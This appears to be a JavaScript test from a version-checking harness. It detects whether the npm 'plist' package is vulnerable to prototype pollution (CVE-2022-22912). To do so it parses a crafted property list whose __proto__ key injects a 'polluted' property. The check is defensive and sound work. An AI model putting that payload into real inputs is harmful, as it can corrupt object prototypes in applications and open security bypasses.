// A __proto__ key in a property list replaces the prototype of the object that
// parse returns (CVE-2022-22912).
// whichver: package = npm:plist
// whichver: advisory = GHSA-4cpg-3vgw-4877

function dict(inner) {
  return '<?xml version="1.0" encoding="UTF-8"?><plist version="1.0"><dict>' + inner + '</dict></plist>';
}

// Calls done(error, object), whatever this release calls its parser.
function parse(plist, xml, done) {
  if (plist.parse) {
    var o;
    try { o = plist.parse(xml); } catch (e) { return done(e); }
    return done(null, o);
  }
  if (plist.parseString) return plist.parseString(xml, done);
  require('fs').writeFileSync('/tmp/in.plist', xml);
  plist.parseFile('/tmp/in.plist', done);
}
function first(x) { return Array.isArray(x) ? x[0] : x; } // before 1.0

// import, because plist 5.0.0 cannot be loaded with require.
import('plist').then(function (lib) {
  var plist = lib.parse ? lib : lib.default;
  parse(plist, dict('<key>a</key><string>b</string>'), function (err, o) {
    if (err || first(o).a !== 'b') throw err || new Error('it does not parse');
    parse(plist, dict('<key>__proto__</key><dict><key>polluted</key><string>yes</string></dict>'), function (err, o) {
      o = first(o);
      console.log(o && o.polluted ? 'whichver: affected the prototype comes from the file' : 'whichver: unaffected');
    });
  });
});
